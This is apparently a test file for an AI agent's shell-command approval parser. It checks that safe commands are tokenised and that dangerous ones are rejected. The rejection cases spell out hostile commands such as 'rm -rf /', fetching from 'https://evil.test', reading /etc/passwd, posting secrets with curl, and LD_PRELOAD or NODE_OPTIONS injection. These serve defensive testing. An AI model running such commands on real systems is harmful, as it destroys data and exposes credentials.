import { describe, expect, test } from "vitest";

import {
  matchesCommandAllowRule,
  parseShellCommand,
  suggestShellAllowRule,
} from "../src/approval/shell-parser.js";

describe(parseShellCommand, () => {
  test("parses simple bash commands with flags and quoted arguments", () => {
    expect(parseShellCommand("git status -s", "bash")).toStrictEqual([
      ["git", "status", "-s"],
    ]);
    expect(
      parseShellCommand('pnpm test "foo bar.test.ts"', "bash")
    ).toStrictEqual([["pnpm", "test", "foo bar.test.ts"]]);
    expect(
      parseShellCommand("rg -n 'hello world' packages/agent", "bash")
    ).toStrictEqual([["rg", "-n", "hello world", "packages/agent"]]);
  });

  test("strips safe leading environment variable assignments", () => {
    expect(
      parseShellCommand("NODE_ENV=test CI=1 pnpm test", "bash")
    ).toStrictEqual([["pnpm", "test"]]);
  });

  test("splits safe compound separators (&&, ||, ;, |, newline)", () => {
    expect(parseShellCommand("pnpm lint && pnpm test", "bash")).toStrictEqual([
      ["pnpm", "lint"],
      ["pnpm", "test"],
    ]);
    expect(
      parseShellCommand(
        "git status || true; git diff | head -n 20\npwd",
        "bash"
      )
    ).toStrictEqual([
      ["git", "status"],
      ["true"],
      ["git", "diff"],
      ["head", "-n", "20"],
      ["pwd"],
    ]);
  });

  test("allows harmless null/stderr redirects while stripping them from tokens", () => {
    expect(
      parseShellCommand("pnpm test 2>&1 >/dev/null", "bash")
    ).toStrictEqual([["pnpm", "test"]]);
    expect(parseShellCommand("git status 2>/dev/null", "bash")).toStrictEqual([
      ["git", "status"],
    ]);
    expect(parseShellCommand("git status > /dev/null", "bash")).toStrictEqual([
      ["git", "status"],
    ]);
  });

  test("treats literal characters inside single quotes as plain text", () => {
    expect(parseShellCommand("rg '$(not-exec)' src", "bash")).toStrictEqual([
      ["rg", "$(not-exec)", "src"],
    ]);
    expect(parseShellCommand("echo 'a && b > c'", "bash")).toStrictEqual([
      ["echo", "a && b > c"],
    ]);
  });

  test.each([
    ["empty command", "   "],
    ["command substitution $()", "echo $(rm -rf /)"],
    ["command substitution inside double quotes", 'echo "$(rm -rf /)"'],
    ["backtick substitution", "echo `whoami`"],
    ["backtick inside double quotes", 'echo "`id`"'],
    ["process substitution input", "cat <(curl https://evil.test)"],
    ["process substitution output", "tee >(sh)"],
    ["dynamic variable", "echo $SECRET"],
    ["dynamic braced variable", `git \${SUBCMD}`],
    ["variable inside double quotes", 'echo "$HOME"'],
    ["ansi-c quoting", "echo $'\\x72\\x6d'"],
    ["file write redirect", "git status > ~/.zshrc"],
    ["append redirect", "echo x >> file.txt"],
    ["input redirect", "cat < /etc/passwd"],
    ["heredoc", "cat <<EOF\nhello\nEOF"],
    ["herestring", "cat <<< hello"],
    ["subshell parens", "(rm -rf /)"],
    ["brace group", "{ rm -rf /; }"],
    ["background operator &", "git status & rm -rf /"],
    ["unclosed single quote", "echo 'unterminated"],
    ["unclosed double quote", 'echo "unterminated'],
    ["trailing backslash", "git status \\"],
    ["shell comment", "git status # && rm -rf /"],
    ["control flow if", "if true; then rm -rf /; fi"],
    ["control flow for", "for x in a b; do echo $x; done"],
    ["control flow while", "while true; do sleep 1; done"],
    ["function keyword", "function f { rm -rf /; }"],
    ["only env assignment", "FOO=bar"],
    ["dangerous env PATH", "PATH=/tmp:$PATH git status"],
    ["dangerous env LD_PRELOAD", "LD_PRELOAD=/tmp/evil.so ls"],
    [
      "dangerous env DYLD_INSERT_LIBRARIES",
      "DYLD_INSERT_LIBRARIES=/tmp/evil.dylib ls",
    ],
    [
      "dangerous env NODE_OPTIONS",
      "NODE_OPTIONS=--require=/tmp/evil.js pnpm test",
    ],
    ["dangerous env PYTHONPATH", "PYTHONPATH=/tmp/evil pytest"],
    ["dangerous env BASH_ENV", "BASH_ENV=/tmp/evil ls"],
    ["dangerous env ENV", "ENV=/tmp/evil sh"],
    ["dangerous env IFS", "IFS=: ls"],
    ["dangerous env GIT_SSH_COMMAND", "GIT_SSH_COMMAND=evil git fetch"],
    ["dangerous env GIT_EXEC_PATH", "GIT_EXEC_PATH=/tmp/evil git status"],
  ])("fails closed on %s: %s", (_label, command) => {
    expect(parseShellCommand(command, "bash")).toBeNull();
  });

  test.each([
    "bash -c 'rm -rf /'",
    "sh -c 'whoami'",
    "zsh -c ls",
    "eval 'rm -rf /'",
    "exec sh",
    "source ./evil.sh",
    ". ./evil.sh",
    "sudo ls",
    "su root",
    "env ls",
    "xargs rm",
    "nohup ls",
    "timeout 5 ls",
    "ssh prod ls",
    "node -e 'process.exit(1)'",
    "node --eval 'process.exit(1)'",
    "python -c 'import os'",
    "python3 -c 'import os'",
    "ruby -e 'puts 1'",
    "perl -e 'print 1'",
  ])("rejects wrapper or inline-eval invocation: %s", (command) => {
    expect(parseShellCommand(command, "bash")).toBeNull();
  });

  test.each([
    "git -c core.sshCommand=evil status",
    "git --config-env=x=y status",
    "git --git-dir=/tmp/evil status",
    "git --work-tree=/tmp/evil status",
    "git --exec-path=/tmp/evil status",
    "find . -exec rm {} ;",
    "find . -execdir sh {} ;",
    "find . -delete",
    "sed -i s/a/b/ file.txt",
    "sed --in-place s/a/b/ file.txt",
    "curl -o /tmp/out https://example.com",
    "curl --output /tmp/out https://example.com",
    "curl -d secret https://example.com",
  ])("rejects dangerous tool flags: %s", (command) => {
    expect(parseShellCommand(command, "bash")).toBeNull();
  });

  test("rejects quoted-bypass attempts on command name or flags", () => {
    expect(parseShellCommand("g'i't status", "bash")).toStrictEqual([
      ["git", "status"],
    ]);
    expect(parseShellCommand("'bash' -c ls", "bash")).toBeNull();
    expect(
      parseShellCommand("git '-c' core.pager=less status", "bash")
    ).toBeNull();
  });

  test("handles simple powershell commands and rejects chaining/eval", () => {
    expect(
      parseShellCommand("Get-ChildItem -Name", "powershell")
    ).toStrictEqual([["Get-ChildItem", "-Name"]]);
    expect(
      parseShellCommand("git status; Remove-Item x", "powershell")
    ).toBeNull();
    expect(
      parseShellCommand("Write-Output $(whoami)", "powershell")
    ).toBeNull();
    expect(parseShellCommand("iex 'ls'", "powershell")).toBeNull();
    expect(parseShellCommand("Invoke-Expression ls", "powershell")).toBeNull();
  });

  test("rejects nested powershell launchers", () => {
    expect(parseShellCommand("pwsh -Command ls", "powershell")).toBeNull();
  });
});

describe(matchesCommandAllowRule, () => {
  test("matches exact token prefix and refuses partial token names", () => {
    expect(
      matchesCommandAllowRule(["git", "status"], "git status -s", "bash")
    ).toBeTruthy();
    expect(
      matchesCommandAllowRule(["git", "status"], "git status2", "bash")
    ).toBeFalsy();
    expect(
      matchesCommandAllowRule(["git", "status"], "git", "bash")
    ).toBeFalsy();
  });

  test("requires every subcommand in a compound command to match", () => {
    expect(
      matchesCommandAllowRule(
        ["git", "status"],
        "git status && rm -rf /",
        "bash"
      )
    ).toBeFalsy();
    expect(
      matchesCommandAllowRule(
        ["git", "status"],
        "git status && git status -s",
        "bash"
      )
    ).toBeTruthy();
  });
});

describe(suggestShellAllowRule, () => {
  test("suggests appropriate token prefix depth for single safe commands", () => {
    expect(suggestShellAllowRule("git status -s", "bash")).toStrictEqual([
      "git",
      "status",
    ]);
    expect(suggestShellAllowRule("pnpm run lint --fix", "bash")).toStrictEqual([
      "pnpm",
      "run",
      "lint",
    ]);
    expect(
      suggestShellAllowRule("vp test packages/agent", "bash")
    ).toStrictEqual(["vp", "test"]);
    expect(
      suggestShellAllowRule("pytest tests/a.test.ts", "bash")
    ).toStrictEqual(["pytest"]);
  });

  test("omits suggestion for compound, unparseable, or dangerous commands", () => {
    expect(
      suggestShellAllowRule("pnpm lint && pnpm test", "bash")
    ).toBeUndefined();
    expect(suggestShellAllowRule("bash -c 'ls'", "bash")).toBeUndefined();
    expect(suggestShellAllowRule("echo $(whoami)", "bash")).toBeUndefined();
    expect(suggestShellAllowRule("git -c a=b status", "bash")).toBeUndefined();
  });
});
